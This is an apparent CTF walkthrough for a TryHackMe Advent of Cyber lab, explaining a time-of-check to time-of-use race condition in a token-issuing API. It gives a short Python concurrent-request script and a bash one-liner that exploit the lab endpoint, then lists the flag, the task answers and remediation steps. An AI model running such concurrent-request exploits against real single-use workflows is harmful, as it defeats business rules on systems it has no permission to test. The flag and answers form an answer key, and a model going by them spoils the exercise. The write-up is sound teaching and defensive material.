# TryHackMe Advent of Cyber 2026 — Day 12

- **Source URL:** https://medium.com/@vishweshdangeti/tryhackme-advent-of-cyber-2026-day-12-last-cookie-standing-walkthrough-a5ef1940ece4
- **Fetched from:** https://medium.com/feed/@vishweshdangeti
- **Fetched:** 2026-12-15
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15049 (id 15049)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### Scenario & Overview

In **Day 12 (Last Cookie Standing)** of TryHackMe’s **Advent of Cyber 2026**, McSkidy investigates suspicious activity in the **Wareville Incident Review Portal**. Although the portal relies on an AI classifier to help triage incident reports, the **GET Bandits** managed to bypass a core business rule: generating **multiple valid investigation tokens** for a single incident report (Report #12), where only one token should ever exist.

By analyzing the backend request lifecycle and sending concurrent HTTP POST requests, we demonstrate how a **Time-of-Check to Time-of-Use (TOCTOU) race condition** allows parallel requests to slip through before the application updates its database state.

### Understanding the Vulnerability: Race Conditions (TOCTOU)

A **race condition** occurs when a system’s behavior depends on the relative timing or interleaving of multiple concurrent operations. Even when each individual step in code looks logically sound, parallel execution can break business rules if shared state is checked and updated without proper synchronization.

### How the Vulnerable Backend Works

When a user clicks **Issue Investigation Token** on the Wareville Incident Review Portal, the browser sends a request to:

HTTP

POST /api/reports/12/issue-token

Behind the scenes, the backend executes a three-step **Check-Then-Act** sequence:

- **Check State:** Query the database to verify whether an investigation token has already been issued for Report 12.
- **Generate Token:** If no token exists yet, generate a new unique investigation token (e.g., INV-12-XXXXXX).
- **Update State:** Save the newly generated token to the database and mark the report as having an issued token.

### Why Parallel Requests Break the Rule

If a single user clicks the button once, Step 3 finishes before any subsequent request reaches Step 1. However, if multiple identical POST requests arrive at the exact same millisecond:

- Request A, Request B, and Request C all reach **Step 1 (Check State)** before any of them has reached **Step 3 (Update State)**.
- Because the database still shows 0 tokens issued for Report 12, **all concurrent requests pass the check**.
- Each thread proceeds to **Step 2** and **Step 3**, issuing multiple valid tokens for the same report.

Notably, the **AI classifier** used to review the report is *not* the root cause of the vulnerability — it merely recommends an action, while the backend API fails to enforce concurrency safety.

### Step-by-Step Exploitation

### 1. Inspecting Expected Behavior

Navigating to the **Wareville Incident Review Portal** (http://\<TARGET\_IP>/) displays **Report #12** along with an **Issue Investigation Token** button and a **Token History** table.

- Clicking **Issue Investigation Token** once generates a single token (for example, INV-12-TWLK86).
- Clicking the button a second time sequentially returns: "Token already issued for this report."
- Clicking **Reset Lab** clears the issued token history so we can test concurrent requests cleanly.

### 2. Sending Concurrent POST Requests

After resetting the lab, we use Python’s concurrent.futures.ThreadPoolExecutor in the AttackBox terminal to fire 10 simultaneous POST requests at the token-issuing endpoint:

Python

import concurrent.futures

import requests

URL = "http://10.49.164.83/api/reports/12/issue-token"

def send\_request(\_):

response = requests.post(URL)

return response.status\_code, response.text

with concurrent.futures.ThreadPoolExecutor(max\_workers=10) as executor:

results = list(executor.map(send\_request, range(10)))

for status, body in results:

print(status, body)

*(Or as a quick one-liner directly in Bash:)*

Bash

`python3 -c 'import concurrent.futures, requests; URL="http://10.49.164.83/api/reports/12/issue-token"; print("\n".join(str(r) for r in concurrent.futures.ThreadPoolExecutor(max_workers=10).map(lambda _: requests.post(URL).json(), range(10))))'`
### 3. Retrieving the Flag

Because multiple threads read the un-updated state simultaneously, several requests return 200 OK with distinct investigation tokens. Refreshing the **Wareville Incident Review Portal** in the browser reveals multiple tokens recorded in the **Token History** table along with the room flag:

Plaintext

`THM{one_token_too_many}`
### Remediation & Defensive Takeaways

As highlighted in the room’s conclusion: **AI can recommend an action, but the backend must enforce security invariants consistently — even under concurrent load.**

To prevent TOCTOU race conditions in token generation or single-use workflows, developers should implement defense-in-depth at the application and database layers:

- **Database Uniqueness Constraints:** Enforce a UNIQUE constraint on report\_id in the investigation\_tokens table so the database rejects duplicate insertions at the storage engine level, regardless of application thread timing.
- **Database Transactions & Row-Level Locking:** Wrap the check-and-insert logic inside an atomic transaction using pessimistic locking (SELECT ... FOR UPDATE) so concurrent transactions wait until the first transaction commits.
- **Atomic Operations:** Combine the check and state transition into a single atomic SQL statement (e.g., INSERT ... ON CONFLICT DO NOTHING in PostgreSQL).
- **Idempotency Keys:** Require clients to send a unique Idempotency-Key header on state-changing POST requests so duplicate retries return the original response rather than creating new resources.

### Task Questions & Answers Summary

### Task 1: Introduction

- **Read the introduction and start the target machine.**
- **Answer:** *No answer needed*

### Task 2: Race Conditions

- **What type of vulnerability occurs when two or more requests compete to change the same state at the same time?**
- **Answer:** Race condition
- **What makes a race condition possible when several requests reach the same resource before the backend updates its state?**
- **Answer:** Timing
- **How many investigation tokens should one report generate?**
- **Answer:** One
- **What HTTP method is used to issue the token?**
- **Answer:** POST
- **Is the AI classifier the root cause of this vulnerability (yea/nay)?**
- **Answer:** Nay
- **What flag is revealed after you generate multiple investigation tokens for the same report?**
- **Answer:** THM{one\_token\_too\_many}

### Task 3: The Race Is Over

- **Complete the room and continue your web security journey.**
- **Answer:** *No answer needed*
